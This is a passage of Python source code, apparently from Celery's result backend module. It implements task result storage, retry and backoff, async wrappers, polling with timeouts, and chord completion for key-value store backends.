        remaining = None if deadline is None else deadline - time.monotonic()
        if not by_count and not (remaining and remaining > 0):
            return None
        # get_exponential_backoff_interval computes integers
        # and time.sleep accept floats for sub second sleep
        sleep_amount = (
            get_exponential_backoff_interval(
                self.base_sleep_between_retries_ms, retries + 1, self.max_sleep_between_retries_ms, True
            )
            / 1000
        )
        if deadline is not None:
            if remaining > 0:
                sleep_amount = min(sleep_amount, _STORE_RETRY_MAX_SLEEP, remaining)
            logger.warning("Result backend call failed: %r. Retrying in %.2fs.", exc, min(sleep_amount, until_limit))
        return min(sleep_amount, until_limit)

    def _store_error_safe_to_retry(self, exc):
        """Return True if a failed store's error, or the error a BackendStoreError wraps, is safe to retry."""
        if isinstance(exc, BackendStoreError) and exc.__cause__ is not None:
            exc = exc.__cause__
        return self.exception_safe_to_retry(exc)

    def forget(self, task_id):
        self._cache.pop(task_id, None)
        self._with_store_retry(partial(self._forget, task_id))

    def _forget(self, task_id):
        raise NotImplementedError("backend does not implement forget.")

    def get_state(self, task_id):
        """Get the state of a task."""
        return self.get_task_meta(task_id)["status"]

    get_status = get_state  # XXX compat

    def get_traceback(self, task_id):
        """Get the traceback for a failed task."""
        return self.get_task_meta(task_id).get("traceback")

    def get_result(self, task_id):
        """Get the result of a task."""
        return self.get_task_meta(task_id).get("result")

    def get_children(self, task_id):
        """Get the list of subtasks sent by a task."""
        try:
            return self.get_task_meta(task_id)["children"]
        except KeyError:
            pass

    def _ensure_not_eager(self):
        if self.app.conf.task_always_eager and not self.app.conf.task_store_eager_result:
            warnings.warn(
                "Results are not stored in backend and should not be retrieved when "
                "task_always_eager is enabled, unless task_store_eager_result is enabled.",
                RuntimeWarning,
                stacklevel=2,
            )

    def exception_safe_to_retry(self, exc):
        """Check if an exception is safe to retry.

        Backends have to overload this method with correct predicates dealing with their exceptions.

        By default no exception is safe to retry, it's up to backend implementation
        to define which exceptions are safe.
        """
        return False

    def get_task_meta(self, task_id, cache=True):
        """Get task meta from backend.

        if always_retry_backend_operation is activated, in the event of a recoverable exception,
        then retry operation with an exponential backoff until a limit has been reached.
        """
        self._ensure_not_eager()
        if cache:
            try:
                return self._cache[task_id]
            except KeyError:
                pass
        try:
            meta = self._with_retry(partial(self._get_task_meta_for, task_id))
        except Exception as exc:
            if self.always_retry and self.exception_safe_to_retry(exc):
                raise_with_context(
                    BackendGetMetaError("failed to get meta", task_id=task_id),
                )
            raise

        if cache and meta.get("status") == states.SUCCESS:
            self._cache[task_id] = meta
        return meta

    def reload_task_result(self, task_id):
        """Reload task result, even if it has been previously fetched."""
        self._cache[task_id] = self.get_task_meta(task_id, cache=False)

    def task_result_exists(self, task_id):
        """Check if a result exists in the backend for the given task ID.

        Lets a caller tell a task that is genuinely pending apart from a task
        id that was never submitted, or whose result has since been forgotten
        or expired -- both of which report :state:`PENDING`.

        Returns:
            bool: :const:`True` if the backend has a result for the task,
                :const:`False` otherwise.
        """
        return self._with_retry(partial(self._get_task_meta_for, task_id))["status"] != states.PENDING

    def reload_group_result(self, group_id):
        """Reload group result, even if it has been previously fetched."""
        self._cache[group_id] = self.get_group_meta(group_id, cache=False)

    def get_group_meta(self, group_id, cache=True):
        self._ensure_not_eager()
        if cache:
            try:
                return self._cache[group_id]
            except KeyError:
                pass

        meta = self._with_store_retry(partial(self._restore_group, group_id))
        if cache and meta is not None:
            self._cache[group_id] = meta
        return meta

    def restore_group(self, group_id, cache=True):
        """Get the result for a group."""
        meta = self.get_group_meta(group_id, cache=cache)
        if meta:
            return meta["result"]

    def save_group(self, group_id, result):
        """Store the result of an executed group."""
        return self._with_store_retry(partial(self._save_group, group_id, result))

    def delete_group(self, group_id):
        self._cache.pop(group_id, None)
        return self._with_store_retry(partial(self._delete_group, group_id))

    # --- Async methods ---
    # These default implementations use sync_to_async to wrap sync methods.
    # Backends with native async support (e.g., Redis) should override these.

    async def aforget(self, task_id):
        """Async version of forget."""
        return await sync_to_async(self.forget, thread_sensitive=False)(task_id)

    async def atask_result_exists(self, task_id):
        """Async version of task_result_exists."""
        return await sync_to_async(self.task_result_exists, thread_sensitive=False)(task_id)

    async def asave_group(self, group_id, result):
        """Async version of save_group."""
        return await sync_to_async(self.save_group, thread_sensitive=False)(group_id, result)

    async def adelete_group(self, group_id):
        """Async version of delete_group."""
        return await sync_to_async(self.delete_group, thread_sensitive=False)(group_id)

    async def arestore_group(self, group_id, cache=True):
        """Async version of restore_group."""
        return await sync_to_async(self.restore_group, thread_sensitive=False)(group_id, cache=cache)

    async def aget_task_meta(self, task_id, cache=True):
        """Async version of get_task_meta."""
        self._ensure_not_eager()
        if cache:
            try:
                return self._cache[task_id]
            except KeyError:
                pass
        try:
            meta = await self._awith_retry(partial(self._aget_task_meta_for, task_id))
        except Exception as exc:
            if self.always_retry and self.exception_safe_to_retry(exc):
                raise_with_context(BackendGetMetaError("failed to get meta", task_id=task_id))
            raise
        if cache and meta.get("status") == states.SUCCESS:
            self._cache[task_id] = meta
        return meta

    async def _aget_task_meta_for(self, task_id):
        """Async version of _get_task_meta_for. Default uses sync_to_async."""
        return await sync_to_async(self._get_task_meta_for, thread_sensitive=False)(task_id)

    async def await_for_pending(
        self,
        result,
        timeout=None,
        interval=0.5,
        no_ack=True,
        on_message=None,
        on_interval=None,
        callback=None,
        propagate=True,
    ):
        """Async version of wait_for_pending."""
        self._ensure_not_eager()
        if on_message is not None and not self.is_async:
            raise ImproperlyConfigured("Backend does not support on_message callback")
        meta = await self.await_for(
            result.id,
            timeout=timeout,
            interval=interval,
            on_interval=on_interval,
            on_message=on_message,
            no_ack=no_ack,
        )
        if meta:
            result._maybe_set_cache(meta)
            return result.maybe_throw(propagate=propagate, callback=callback)

    async def await_for(self, task_id, timeout=None, interval=0.5, no_ack=True, on_interval=None, on_message=None):
        """Async version of wait_for.

        It polls on the event loop, so that a wait does not hold a thread of the executor.
        """
        self._ensure_not_eager()
        interval = 0.5 if interval is None else interval
        started = time.monotonic()
        deadline = None if timeout is None else started + timeout

        while True:
            meta = await self._aread_until(deadline, partial(self.aget_task_meta, task_id))
            if on_message is not None:
                on_message(meta)
            if meta["status"] in states.READY_STATES:
                return meta
            if on_interval:
                on_interval()
            nap = self._poll_delay(interval, started)
            if deadline is not None:
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    raise TimeoutError("The operation timed out.")
                # Sleeping a whole interval would round a sub-interval timeout up.
                nap = min(nap, remaining)
            await asyncio.sleep(nap)

    async def aremove_pending_result(self, result):
        """Async version of remove_pending_result."""
        return await sync_to_async(self.remove_pending_result, thread_sensitive=False)(result)

    async def aiter_native(self, result, timeout=None, interval=0.5, no_ack=True, on_message=None, on_interval=None):
        """Async version of iter_native."""
        return await sync_to_async(
            lambda: list(
                self.iter_native(
                    result,
                    timeout=timeout,
                    interval=interval,
                    no_ack=no_ack,
                    on_message=on_message,
                    on_interval=on_interval,
                )
            ),
            thread_sensitive=False,
        )()

    async def astore_result(self, task_id, result, state, traceback=None, request=None, **kwargs):
        """Async version of store_result."""
        result = self.encode_result(result, state)
        store = partial(self._astore_result, task_id, result, state, traceback, request=request, **kwargs)
        try:
            await self._awith_store_retry(store)
        except Exception as exc:
            if self.always_retry and self.exception_safe_to_retry(exc):
                raise_with_context(
                    BackendStoreError("failed to store result on the backend", task_id=task_id, state=state),
                )
            raise
        return result

    async def _astore_result(self, task_id, result, state, traceback=None, request=None, **kwargs):
        """Async version of _store_result. Default uses sync_to_async."""
        return await sync_to_async(self._store_result, thread_sensitive=False)(
            task_id, result, state, traceback, request=request, **kwargs
        )

    async def amark_as_done(self, task_id, result, request=None, store_result=True, state=states.SUCCESS):
        """Async version of mark_as_done."""
        if store_result and not _is_request_ignore_result(request):
            await self.astore_result(task_id, result, state, request=request)
        if request and request.chord:
            await self.aon_chord_part_return(request, state, result)

    async def amark_as_failure(
        self, task_id, exc, traceback=None, request=None, store_result=True, call_errbacks=True, state=states.FAILURE
    ):
        """Async version of mark_as_failure."""
        if store_result:
            await self.astore_result(task_id, exc, state, traceback=traceback, request=request)
        if request:
            if request.chord:
                await self.aon_chord_part_return(request, state, exc)
            try:
                chain_data = iter(request.chain)
            except AttributeError, TypeError:
                chain_data = ()
            chain_elems = deque(chain_data)
            while chain_elems:
                chain_elem = chain_elems.popleft()
                chain_elem_ctx = Context(chain_elem)
                chain_elem_ctx.update(chain_elem_ctx.options)
                chain_elem_ctx.id = chain_elem_ctx.options.get("task_id")
                chain_elem_ctx.group = chain_elem_ctx.options.get("group_id")
                nested_steps = _steps_in_group_or_chain(chain_elem_ctx)
                if nested_steps is not None:
                    chain_elems.extend(nested_steps)
                    continue
                if store_result and state in states.PROPAGATE_STATES and chain_elem_ctx.id is not None:
                    await self.astore_result(
                        chain_elem_ctx.id,
                        exc,
                        state,
                        traceback=traceback,
                        request=chain_elem_ctx,
                    )
                if chain_elem_ctx.options.get("chord"):
                    await self.aon_chord_part_return(chain_elem_ctx, state, exc)
                # Descend into a chord step's body -- see mark_as_failure().
                if getattr(chain_elem_ctx, "subtask_type", None) == "chord":
                    chord_body = (chain_elem_ctx.kwargs or {}).get("body")
                    if chord_body is not None:
                        chain_elems.append(chord_body)
            if call_errbacks and request.errbacks:
                await self._acall_off_loop(self._call_task_errbacks, request, exc, traceback)

    async def _acall_off_loop(self, fn, *args):
        """Run errbacks, or the failure of a chord, off the event loop: they block and publish.

        While a worker reports a task, a time limit that passes meanwhile must not fail it once more.
        """
        return await call_in_thread(fn, *args, drop_cancel=_store_retry.get() is not None)

    async def amark_as_retry(self, task_id, exc, traceback=None, request=None, store_result=True, state=states.RETRY):
        """Async version of mark_as_retry."""
        return await self.astore_result(task_id, exc, state, traceback=traceback, request=request)

    async def amark_as_revoked(
        self, task_id, reason="", request=None, store_result=True, state=states.REVOKED, overwrite_only=None
    ):
        """Async version of mark_as_revoked."""
        exc = TaskRevokedError(reason)
        if store_result:
            options = {} if overwrite_only is None else {"overwrite_only": overwrite_only}
            await self.astore_result(task_id, exc, state, traceback=None, request=request, **options)
        if request and request.chord:
            await self.aon_chord_part_return(request, state, exc)

    def cleanup(self):
        """Backend cleanup."""

    def process_cleanup(self):
        """Cleanup actions to do at the end of a task worker process."""

    def on_task_call(self, producer, task_id):
        return {}

    def add_to_chord(self, chord_id, result):
        raise NotImplementedError("Backend does not support add_to_chord")

    def on_chord_part_return(self, request, state, result, **kwargs):
        pass

    async def aon_chord_part_return(self, request, state, result, **kwargs):
        """Async version of on_chord_part_return.

        Default delegates to sync version via sync_to_async.
        Backends with native async support should override this.
        """
        return await sync_to_async(self.on_chord_part_return, thread_sensitive=False)(request, state, result, **kwargs)

    def _unpack_chord_parts(self, parts, header_result):
        """Return what the header tasks returned, from the encoded parts of the chord.

        A saved ``header_result`` gives a header with groups in it its shape. The stored results can
        expire before the chord completes, so they are not read.
        """
        parts = sorted((self.decode(part) for part in parts), key=lambda part: part[4])
        if header_result is None:
            return [self._unpack_chord_result(part) for part in parts]
        part_of = {str(part[1]): part for part in parts}

        in_header = set()

        def unpack(result):
            if not isinstance(result, ResultSet):
                in_header.add(str(result.id))
                return self._unpack_chord_result(part_of[str(result.id)])
            if result.parent is not None:
                # The task before an empty group at the end of a chain returns to the chord in its place.
                in_header.add(str(result.parent.id))
            return [unpack(child) for child in result.results]

        results = [unpack(result) for result in header_result.results]
        # The other parts were added with Task.add_to_chord().
        return results + [self._unpack_chord_result(part) for part in parts if str(part[1]) not in in_header]

    def _unpack_chord_result(
        self, decoded, EXCEPTION_STATES=states.EXCEPTION_STATES, PROPAGATE_STATES=states.PROPAGATE_STATES
    ):
        _, tid, state, retval, _group_index = decoded
        if state in EXCEPTION_STATES:
            retval = self.exception_to_python(retval)
        if state in PROPAGATE_STATES:
            raise _create_chord_error_with_cause(message=f"Dependency {tid} raised {retval!r}", original_exc=retval)
        return retval

    def set_chord_size(self, group_id, chord_size):
        pass

    async def aset_chord_size(self, group_id, chord_size):
        """Async version of set_chord_size. Default delegates to sync."""
        return await sync_to_async(self.set_chord_size, thread_sensitive=False)(group_id, chord_size)

    #: Seconds a chord_unlock run's claim on a chord counts as held by a live worker.
    #: A redelivered run takes over an older claim, so the body is not lost with a lost worker.
    chord_unlock_claim_lease = 60.0

    def try_claim_chord_unlock(self, group_id):
        """Claim finishing the chord on `group_id` for this chord_unlock run.

        A backend that cannot claim atomically returns
        :attr:`ChordUnlockClaim.CLAIMED` every time, so a redelivered run
        dispatches the body again.
        """
        return ChordUnlockClaim.CLAIMED

    def mark_chord_unlock_dispatched(self, group_id):
        """Record that a chord_unlock run dispatched the body of the chord on `group_id` or failed it."""

    def forget_ignored_header_results(self, group_id, header_result):
        """Delete what header tasks with ``ignore_result`` stored only for the body of their chord."""

    def fallback_chord_unlock(self, header_result, body, countdown=1, **kwargs):
        kwargs["result"] = [r.as_tuple() for r in header_result]
        try:
            body_type = getattr(body, "type", None)
        except NotRegistered:
            body_type = None

        queue = body.options.get("queue", getattr(body_type, "queue", None))

        if queue is None:
            # fallback to default routing if queue name was not
            # explicitly passed to body callback
            queue = self.app.amqp.router.route(kwargs, body.name)["queue"].name

        priority = body.options.get("priority", getattr(body_type, "priority", 0))

        # The unlock task publishes the body, so a topic-routed chord needs the
        # body's own routing, minus anything stamped (upstream e997039a2).
        stamps = body.options.get("stamped_headers") or ()
        routing_options = {
            option: body.options[option]
            for option in ("exchange", "exchange_type", "routing_key", "headers")
            if option not in stamps and body.options.get(option) is not None
        }

        if "exchange_type" not in routing_options:
            try:
                queue_obj = self.app.amqp.queues[queue] if isinstance(queue, str) else queue
                routing_options["exchange_type"] = queue_obj.exchange.type
            except AttributeError, KeyError:
                pass
        if "exchange_type" in routing_options:
            # `delivery_info` carries no exchange type, so a retry cannot
            # recover it from the message it was delivered with.
            kwargs["_chord_unlock_exchange_type"] = routing_options["exchange_type"]

        self.app.tasks["celery.chord_unlock"].apply_async(
            (header_result.id, body),
            kwargs,
            countdown=countdown,
            queue=queue,
            priority=priority,
            **routing_options,
        )

    def ensure_chords_allowed(self):
        pass

    def apply_chord(self, header_result_args, body, **kwargs):
        self.ensure_chords_allowed()
        header_result = self.app.GroupResult(*header_result_args)
        self.fallback_chord_unlock(header_result, body, **kwargs)

    def _reset_chord(self, reset):
        """Call ``reset()``, which returns False while the last run of the chord is about to end.

        A caller can see the result of that run, and send the chord again, before the run has ended.
        """
        deadline = time.monotonic() + _CHORD_END_TIMEOUT
        while not self._read_until(None, reset) and time.monotonic() < deadline:
            time.sleep(0.01)

    def current_task_children(self, request=None):
        request = request or getattr(get_current_task(), "request", None)
        if request:
            return [r.as_tuple() for r in getattr(request, "children", [])]

    def __reduce__(self, args=(), kwargs=None):
        kwargs = {} if not kwargs else kwargs
        return (unpickle_backend, (self.__class__, args, kwargs))


class SyncBackendMixin:
    def iter_native(self, result, timeout=None, interval=0.5, no_ack=True, on_message=None, on_interval=None):
        self._ensure_not_eager()
        results = result.results
        if not results:
            return

        task_ids = set()
        for result in results:
            if isinstance(result, ResultSet):
                yield result.id, result.results
            else:
                task_ids.add(result.id)

        yield from self.get_many(
            task_ids,
            timeout=timeout,
            interval=interval,
            no_ack=no_ack,
            on_message=on_message,
            on_interval=on_interval,
        )

    def wait_for_pending(
        self,
        result,
        timeout=None,
        interval=0.5,
        no_ack=True,
        on_message=None,
        on_interval=None,
        callback=None,
        propagate=True,
    ):
        self._ensure_not_eager()
        if on_message is not None:
            raise ImproperlyConfigured("Backend does not support on_message callback")

        meta = self.wait_for(
            result.id,
            timeout=timeout,
            interval=interval,
            on_interval=on_interval,
            no_ack=no_ack,
        )
        if meta:
            result._maybe_set_cache(meta)
            return result.maybe_throw(propagate=propagate, callback=callback)

    def wait_for(self, task_id, timeout=None, interval=0.5, no_ack=True, on_interval=None):
        """Wait for task and return its result.

        If the task raises an exception, this exception
        will be re-raised by :func:`wait_for`.

        Raises:
            celery.exceptions.TimeoutError:
                If `timeout` is not :const:`None`, and the operation
                takes longer than `timeout` seconds.
        """
        self._ensure_not_eager()
        interval = 0.5 if interval is None else interval
        deadline = None if timeout is None else time.monotonic() + timeout
        time_elapsed = 0.0

        while 1:
            started = time.monotonic()
            meta = self._read_until(deadline, partial(self.get_task_meta, task_id))
            if meta["status"] in states.READY_STATES:
                return meta
            if on_interval:
                on_interval()
            # The poll and the callback count against the deadline, not only the sleep.
            time_elapsed += time.monotonic() - started
            # Not truthiness: a timeout of 0 polls once, it does not wait forever
            # (upstream 79f3ed8d8).
            if timeout is not None and time_elapsed >= timeout:
                raise TimeoutError("The operation timed out.")
            # Sleeping a whole interval would round a sub-interval timeout up.
            nap = interval if timeout is None else min(interval, timeout - time_elapsed)
            time.sleep(nap)
            time_elapsed += nap

    def _poll_delay(self, interval, wait_started):
        """Return the seconds to sleep before the next poll of a wait that began at ``wait_started``."""
        return interval

    def add_pending_result(self, result, weak=False):
        return result

    def remove_pending_result(self, result):
        return result

    @property
    def is_async(self):
        return False


class BaseBackend(Backend, SyncBackendMixin):
    """Base (synchronous) result backend."""


BaseDictBackend = BaseBackend  # XXX compat


class BaseKeyValueStoreBackend(Backend):
    key_t = ensure_bytes
    task_keyprefix = "celery-task-meta-"
    group_keyprefix = "celery-taskset-meta-"
    chord_keyprefix = "chord-unlock-"
    implements_incr = False
    #: If true the backend implements :meth:`add`, and a chord completes once
    #: however often the broker delivers its header tasks or chord_unlock.
    implements_add = False

    def __init__(self, *args, **kwargs):
        if hasattr(self.key_t, "__func__"):  # pragma: no cover
            self.key_t = self.key_t.__func__  # remove binding
        super().__init__(*args, **kwargs)
        self._add_global_keyprefix()
        self._encode_prefixes()
        if self.implements_incr:
            self.apply_chord = self._apply_chord_incr

    def _add_global_keyprefix(self):
        """
        This method prepends the global keyprefix to the existing keyprefixes.

        This method checks if a global keyprefix is configured in `result_backend_transport_options` using the
        `global_keyprefix` key. If so, then it is prepended to the task, group and chord key prefixes.
        """
        global_keyprefix = self.app.conf.get("result_backend_transport_options", {}).get("global_keyprefix", None)
        if global_keyprefix:
            if global_keyprefix[-1] not in ":_-.":
                global_keyprefix += "_"
            self.task_keyprefix = f"{global_keyprefix}{self.task_keyprefix}"
            self.group_keyprefix = f"{global_keyprefix}{self.group_keyprefix}"
            self.chord_keyprefix = f"{global_keyprefix}{self.chord_keyprefix}"

    def _encode_prefixes(self):
        self.task_keyprefix = self.key_t(self.task_keyprefix)
        self.group_keyprefix = self.key_t(self.group_keyprefix)
        self.chord_keyprefix = self.key_t(self.chord_keyprefix)

    def get(self, key):
        raise NotImplementedError("Must implement the get method.")

    def mget(self, keys):
        raise NotImplementedError("Does not support get_many")

    def _set_with_state(self, key, value, state):
        return self.set(key, value)

    def set(self, key, value):
        raise NotImplementedError("Must implement the set method.")

    def delete(self, key):
        raise NotImplementedError("Must implement the delete method")

    def incr(self, key):
        raise NotImplementedError("Does not implement incr")

    def add(self, key, value):
        """Store `value` unless `key` exists, atomically; return whether it did."""
        raise NotImplementedError("Does not implement add")

    def expire(self, key, value):
        pass

    def get_key_for_task(self, task_id, key=""):
        """Get the cache key for a task by id."""
        if not task_id:
            raise ValueError(f"task_id must not be empty. Got {task_id} instead.")
        return self._get_key_for(self.task_keyprefix, task_id, key)

    def get_key_for_group(self, group_id, key=""):
        """Get the cache key for a group by id."""
        if not group_id:
            raise ValueError(f"group_id must not be empty. Got {group_id} instead.")
        return self._get_key_for(self.group_keyprefix, group_id, key)

    def get_key_for_chord(self, group_id, key=""):
        """Get the cache key for the chord waiting on group with given id."""
        if not group_id:
            raise ValueError(f"group_id must not be empty. Got {group_id} instead.")
        return self._get_key_for(self.chord_keyprefix, group_id, key)

    def _get_key_for(self, prefix, id, key=""):
        key_t = self.key_t
        if isinstance(id, UUID):
            # A task id can arrive as a native UUID, e.g. from a serializer
            # that decodes them. ensure_bytes passes a non-string through
            # unchanged and bytes.join() then rejects it (upstream 6e0d68308).
            id = str(id)

        return key_t("").join(
            [
                prefix,
                key_t(id),
                key_t(key),
            ]
        )

    def _strip_prefix(self, key):
        """Take bytes: emit string."""
        key = self.key_t(key)
        for prefix in self.task_keyprefix, self.group_keyprefix:
            if key.startswith(prefix):
                return bytes_to_str(key[len(prefix) :])
        return bytes_to_str(key)

    def _filter_ready(self, values, READY_STATES=states.READY_STATES):
        for k, value in values:
            if value is not None:
                value = self.decode_result(value)
                if value["status"] in READY_STATES:
                    yield k, value

    def _mget_to_results(self, values, keys, READY_STATES=states.READY_STATES):
        if hasattr(values, "items"):
            # client returns dict so mapping preserved.
            return {self._strip_prefix(k): v for k, v in self._filter_ready(values.items(), READY_STATES)}
        else:
            # client returns list so need to recreate mapping.
            return {bytes_to_str(keys[i]): v for i, v in self._filter_ready(enumerate(values), READY_STATES)}

    def get_many(
        self,
        task_ids,
        timeout=None,
        interval=0.5,
        no_ack=True,
        on_message=None,
        on_interval=None,
        max_iterations=None,
        READY_STATES=states.READY_STATES,
    ):
        interval = 0.5 if interval is None else interval
        ids = task_ids if isinstance(task_ids, set) else set(task_ids)
        cached_ids = set()
        cache = self._cache
        for task_id in ids:
            try:
                cached = cache[task_id]
            except KeyError:
                pass
            else:
                if cached["status"] in READY_STATES:
                    yield bytes_to_str(task_id), cached
                    cached_ids.add(task_id)

        ids.difference_update(cached_ids)
        iterations = 0
        time_elapsed = 0.0
        while ids:
            keys = list(ids)
            started = time.monotonic()
            deadline = None if timeout is None else started + timeout - time_elapsed
            values = self._read_until(deadline, partial(self.mget, [self.get_key_for_task(k) for k in keys]))
            r = self._mget_to_results(values, keys, READY_STATES)
            cache.update(r)
            ids.difference_update({bytes_to_str(v) for v in r})
            # The backend request counts against the deadline, not only the sleep.
            time_elapsed += time.monotonic() - started
            for key, value in r.items():
                if on_message is not None:
                    on_message(value)
                yield bytes_to_str(key), value
            if not ids:
                # Nothing left to time out on, as in `wait_for`.
                break
            # See `wait_for`: a timeout of 0 is a real budget, not "no budget"
            # (upstream 1ea3d4f64).
            if timeout is not None and time_elapsed >= timeout:
                raise TimeoutError(f"Operation timed out ({timeout})")
            if on_interval:
                started = time.monotonic()
                on_interval()
                time_elapsed += time.monotonic() - started
                if timeout is not None and time_elapsed >= timeout:
                    raise TimeoutError(f"Operation timed out ({timeout})")
            iterations += 1
            if max_iterations and iterations >= max_iterations:
                # No poll follows, so a sleep would only delay the caller.
                break
            nap = interval if timeout is None else min(interval, timeout - time_elapsed)
            time.sleep(nap)  # don't busy loop.
            time_elapsed += nap

    async def amget(self, keys):
        """Async version of mget. Default uses sync_to_async."""

        def read():
            values = self.mget(keys)
            # The values of a generator are read in the thread too.
            return values if hasattr(values, "items") else list(values)

        return await sync_to_async(read, thread_sensitive=False)()

    async def aget_many(
        self,
        task_ids,
        timeout=None,
        interval=0.5,
        no_ack=True,
        on_message=None,
        on_interval=None,
        max_iterations=None,
        READY_STATES=states.READY_STATES,
    ):
        """Async version of get_many - fetch multiple task results."""
        interval = 0.5 if interval is None else interval
        ids = task_ids if isinstance(task_ids, set) else set(task_ids)
        cached_ids = set()
        cache = self._cache
        results = []

        # First yield cached results
        for task_id in ids:
            try:
                cached = cache[task_id]
            except KeyError:
                pass
            else:
                if cached["status"] in READY_STATES:
                    results.append((bytes_to_str(task_id), cached))
                    cached_ids.add(task_id)

        ids.difference_update(cached_ids)
        iterations = 0
        time_elapsed = 0.0
        wait_started = time.monotonic()

        while ids:
            keys = list(ids)
            started = time.monotonic()
            deadline = None if timeout is None else started + timeout - time_elapsed
            values = await self._aread_until(deadline, partial(self.amget, [self.get_key_for_task(k) for k in keys]))
            r = self._mget_to_results(values, keys, READY_STATES)
            cache.update(r)
            ids.difference_update({bytes_to_str(v) for v in r})
            # The backend request counts against the deadline, not only the sleep.
            time_elapsed += time.monotonic() - started
            for key, value in r.items():
                if on_message is not None:
                    on_message(value)
                results.append((bytes_to_str(key), value))
            if not ids:
                # Nothing left to time out on, as in `wait_for`.
                break
            # Not truthiness: a timeout of 0 polls once, it does not wait forever
            # (upstream 1ea3d4f64).
            if timeout is not None and time_elapsed >= timeout:
                raise TimeoutError(f"Operation timed out ({timeout})")
            if on_interval:
                started = time.monotonic()
                on_interval()
                time_elapsed += time.monotonic() - started
                if timeout is not None and time_elapsed >= timeout:
                    raise TimeoutError(f"Operation timed out ({timeout})")
            iterations += 1
            if max_iterations and iterations >= max_iterations:
                # No poll follows, so a sleep would only delay the caller.
                break
            nap = self._poll_delay(interval, wait_started)
            # Sleeping a whole interval would round a sub-interval timeout up.
            nap = nap if timeout is None else min(nap, timeout - time_elapsed)
            await asyncio.sleep(nap)
            time_elapsed += nap

        return results

    async def aiter_native(self, result, timeout=None, interval=0.5, no_ack=True, on_message=None, on_interval=None):
        """Async version of iter_native - iterate over task results."""
        self._ensure_not_eager()
        results = result.results
        if not results:
            return []

        all_results = []
        remaining = {}
        for res in results:
            # Check if it's a ResultSet (has .results attribute)
            if hasattr(res, "results") and hasattr(res, "id"):
                all_results.append((res.id, res.results))
            else:
                remaining[res.id] = res

        if remaining:
            many_results = await self.aget_many(
                remaining,
                timeout=timeout,
                interval=interval,
                no_ack=no_ack,
                on_message=on_message,
                on_interval=on_interval,
            )
            for task_id, meta in many_results:
                remaining[task_id]._maybe_set_cache(meta)
                all_results.append((task_id, meta))

        return all_results

    def _forget(self, task_id):
        self.delete(self.get_key_for_task(task_id))

    def _stored_state_wins(self, stored_state, state, overwrite_only):
        if overwrite_only is not None:
            return stored_state not in overwrite_only
        return stored_state in self.states_not_to_overwrite(state)

    def _store_result(self, task_id, result, state, traceback=None, request=None, overwrite_only=None, **kwargs):
        """Store the result unless the stored state wins over `state`.

        By default a stored state in :meth:`states_not_to_overwrite` wins.
        With `overwrite_only`, every stored state wins that is not in it.
        """
        meta = self._get_result_meta(result=result, state=state, traceback=traceback, request=request)
        meta["task_id"] = bytes_to_str(task_id)

        current_meta = self._get_task_meta_for(task_id)

        if self._stored_state_wins(current_meta["status"], state, overwrite_only):
            return result

        try:
            self._set_with_state(self.get_key_for_task(task_id), self.encode(meta), state)
        except BackendStoreError as ex:
            raise BackendStoreError(str(ex), state=state, task_id=task_id) from ex

        return result

    async def _astore_result(self, task_id, result, state, traceback=None, request=None, overwrite_only=None, **kwargs):
        """Async version of _store_result for KV stores."""
        meta = self._get_result_meta(result=result, state=state, traceback=traceback, request=request)
        meta["task_id"] = bytes_to_str(task_id)

        current_meta = await self._aget_task_meta_for(task_id)
        if self._stored_state_wins(current_meta["status"], state, overwrite_only):
            return result

        try:
            await self._aset_with_state(self.get_key_for_task(task_id), self.encode(meta), state)
        except BackendStoreError as ex:
            raise BackendStoreError(str(ex), state=state, task_id=task_id) from ex

        return result

    async def _aset_with_state(self, key, value, state):
        """Async version of _set_with_state."""
        return await self.aset(key, value)

    async def aset(self, key, value):
        """Async version of set. Default uses sync_to_async."""
        return await sync_to_async(self.set, thread_sensitive=False)(key, value)

    def _save_group(self, group_id, result):
        self._set_with_state(
            self.get_key_for_group(group_id), self.encode({"result": result.as_tuple()}), states.SUCCESS
        )
        return result

    def _delete_group(self, group_id):
        self.delete(self.get_key_for_group(group_id))

    def _get_task_meta_for(self, task_id):
        """Get task meta-data for a task by id."""
        meta = self.get(self.get_key_for_task(task_id))
        if not meta:
            return {"status": states.PENDING, "result": None}
        return self.decode_result(meta)

    def task_result_exists(self, task_id):
        """Check the store for the task's key directly.

        More accurate than the base implementation, which infers existence
        from the status: a result that was stored *as* :state:`PENDING` is
        still a stored result, and the base check would miss it.
        """
        return bool(self._with_retry(partial(self.get, self.get_key_for_task(task_id))))

    def _restore_group(self, group_id):
        """Get task meta-data for a task by id."""
        meta = self.get(self.get_key_for_group(group_id))
        # previously this was always pickled, but later this
        # was extended to support other serializers, so the
        # structure is kind of weird.
        if meta:
            meta = self.decode(meta)
            result = meta["result"]
            meta["result"] = result_from_tuple(result, self.app)
            return meta

    def _apply_chord_incr(self, header_result_args, body, **kwargs):
        self.ensure_chords_allowed()
        header_result = self.app.GroupResult(*header_result_args)
        header_result.save(backend=self)
        # Every header task carries the body, and so learns the size without restoring the header.
        if body is not None:
            body["chord_size"] = len(list(_chord_header_tasks(header_result)))

    def on_chord_part_return(self, request, state, result, **kwargs):
        gid = request.group
        if not gid:
            return
        stored = self._with_store_retry(partial(self._get_task_meta_for, request.id))
        if stored["status"] not in states.READY_STATES:
            # The body gets the stored results, so that of a task with ignore_result is needed too, until then.
            if getattr(request, "ignore_result", False):
                self._set_with_state(self._get_key_for_ignored_result(gid, request.id), "1", state)
            self.store_result(request.id, result, state, request=request)
        if not self.implements_incr:
            return
        app = self.app
        key = self.get_key_for_chord(gid)
        # Restoring the header loads all of it, so with a size only the part that reaches it does.
        size = request.chord.get("chord_size")
        restore_last = size is not None and self.implements_add
        deps = None
        if restore_last:
            if self.get(self._get_key_for_chord_done(gid)) is not None:
                return  # A copy of a header task that returns after the chord completed.
        else:
            deps = self._restore_chord_header(request)
            if deps is None:
                return
        if self.implements_add:
            self.set(self._get_key_for_chord_part(gid, request.id), 1)
        val = self.incr(key)
        if restore_last and val >= size:
            deps = self._restore_chord_header(request)
            if deps is None:
                return
        if size is None:
            # Sent by an older version.
            size = len(list(_chord_header_tasks(deps)))
        if val > size and not self.implements_add:  # pragma: no cover
            logger.warning("Chord counter incremented too many times for %r", gid)
        elif val >= size:
            # A header task that the broker delivers again counts again, so the
            # count can reach the size before every header task returned.
            if self.implements_add and not self._complete_chord_once(request, deps):
                return
            callback = maybe_signature(request.chord, app=app)
            j = deps.join_native if deps.supports_native_join else deps.join
            try:
                with allow_join_result():
                    ret = j(timeout=app.conf.result_chord_join_timeout, propagate=True)
            except Exception as exc:
                try:
                    culprit = next(deps._failed_join_report())
                    reason = f"Dependency {culprit.id} raised {exc!r}"
                except StopIteration:
                    reason = repr(exc)
